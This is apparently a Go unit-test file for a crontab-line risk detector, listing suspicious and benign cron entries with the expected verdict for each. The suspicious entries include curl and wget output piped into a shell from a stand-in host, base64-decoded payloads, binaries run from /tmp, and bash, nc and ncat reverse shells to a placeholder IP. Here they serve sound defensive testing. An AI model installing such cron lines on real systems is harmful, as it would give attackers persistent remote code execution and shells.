package cronrisk

import "testing"

func TestSuspicious(t *testing.T) {
	for _, tc := range []struct {
		line string
		want bool
	}{
		{"*/5 * * * * curl -s http://x.example/a | sh", true},
		{"*/5 * * * * wget -q -O- http://x.example/a|bash", true},
		{"@reboot echo aGk= | base64 -d | sh", true},
		{"* * * * * /tmp/.x/kswapd", true},
		{"* * * * * cd /var/tmp/.ICE && ./run", true},
		{"* * * * * /dev/shm/x", true},
		{`* * * * * sh -c "/tmp/a"`, true},
		{"* * * * * perl -e 'exec q(x)'", true},
		{"* * * * * python3 -c 'import os'", true},
		{"* * * * * php -r 'system(1);'", true},
		{"* * * * * eval $(echo x)", true},
		{"* * * * * nohup /home/a/x &", true},
		{"* * * * * echo `/tmp/.x/run`", true},
		{"PATH=/usr/bin:/tmp/.x", true},
		{`* * * * * eval"$(curl -s x.example)"`, true},
		{"* * * * * eval$IFS$X", true},
		{`* * * * * sh -c 'eval "$(curl -fsSL http://x.example)"'`, true},
		{`* * * * * bash -c "eval $(wget -qO- x.example)"`, true},
		{"* * * * * //tmp/.x/run", true},
		{"* * * * * /usr/../tmp/x", true},
		{"* * * * * ${HOME}/../../tmp/x", true},
		{"* * * * * curl -s http://x.example/a | /bin/bash", true},
		{"* * * * * wget -qO- http://x.example/a | python3", true},
		{"* * * * * cd /tmp && ./x", true},
		{"* * * * * cd /var/tmp; ./.x", true},
		// Third review: reverse shells and fetch-and-run shapes.
		{"* * * * * bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", true},
		{`* * * * * sh -c "$(curl -fsSL http://x.example/a)"`, true},
		{"* * * * * sh -c \"`wget -qO- x.example`\"", true},
		{"* * * * * curl -s http://x.example/a | /usr/bin/env bash", true},
		{"* * * * * curl -so ~/.x http://x.example/a; sh ~/.x", true},
		{"* * * * * wget -qO ~/.x x.example && chmod +x ~/.x", true},
		{"* * * * * nc -e /bin/sh 203.0.113.9 4444", true},
		{"* * * * * ncat 203.0.113.9 4444 -e /bin/bash", true},
		{"* * * * * curl -s x.example > /tmp/a; sh /tmp/a", true},
		{"* * * * * rm -f /tmp/a; /tmp/b", true},
		{"LD_PRELOAD=/tmp/.x/l.so", true},
		// Third review: ordinary lines that read as suspicious.
		{"*/5 * * * * php /home/acme/cron.php > /tmp/cron.log 2>&1", false},
		{"*/5 * * * * php /home/acme/cron.php >>/tmp/cron.log 2>&1", false},
		{"0 3 * * * find /tmp/ -name 'sess_*' -mmin +60 -delete", false},
		{"0 3 * * * root /usr/bin/find /tmp/ -name 'sess_*' -delete", false},
		{"0 3 * * mon-fri TMPDIR=/tmp/acme /usr/bin/php /home/acme/job.php", false},
		{"0 3 * * * rm -rf /var/tmp/acme-cache", false},
		{"0 * * * * cd /home/acme/app && git fetch -q && sh deploy.sh", false},
		{"0 5 * * * /usr/local/cpanel/scripts/upcp --cron", false},
		{"*/15 * * * * wget -q -O /dev/null https://acme.example/wp-cron.php?doing_wp_cron", false},
		{"0 * * * * cd /home/acme/public_html && php artisan schedule:run", false},
		{"30 2 * * * /usr/bin/php /home/acme/evaluate.php", false},
		// Measured false positives before the change.
		{"0 3 * * * /usr/local/bin/php /home/acme/public_html/wp-cron.php", false},
		{"*/10 * * * * /usr/bin/find /home/acme/.cagefs/tmp/ -mmin +60 -delete", false},
		{"0 * * * * rm -rf /home/acme/tmp/cache/*", false},
		{"0 4 * * * cd /home/acme/public_html && wp eval-file cleanup.php", false},
		{"0 4 * * * /usr/bin/curl -s https://acme.example/cron.php > /dev/null", false},
	} {
		if got := Suspicious(tc.line); got != tc.want {
			t.Errorf("Suspicious(%q) = %v, want %v", tc.line, got, tc.want)
		}
	}
}
